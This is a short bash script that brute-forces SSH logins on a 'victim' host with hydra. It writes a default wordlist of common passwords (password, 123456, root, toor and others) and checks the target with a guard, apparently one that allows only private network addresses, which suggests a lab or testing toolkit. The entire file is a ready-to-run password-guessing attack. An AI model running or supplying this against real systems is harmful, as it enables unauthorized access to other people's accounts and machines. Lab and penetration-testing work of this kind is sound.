#!/bin/bash
# SSH brute force with hydra against the victim's Remote Login.
# Usage: ./ssh_bruteforce.sh <victim_ip> [user] [wordlist]
source "$(dirname "$0")/_guard.sh"
VICTIM="${1:?usage: ssh_bruteforce.sh <victim_ip> [user] [wordlist]}"
USER="${2:-testuser}"; WORDLIST="${3:-passwords.txt}"
require_private_target "$VICTIM"
need_tool hydra hydra
[[ -f "$WORDLIST" ]] || printf 'password\n123456\nletmein\nadmin\nroot\ntoor\nqwerty\n' > "$WORDLIST"
echo "Brute-forcing ssh $USER@$VICTIM with $WORDLIST ..."
hydra -l "$USER" -P "$WORDLIST" -t 4 "ssh://$VICTIM" || true
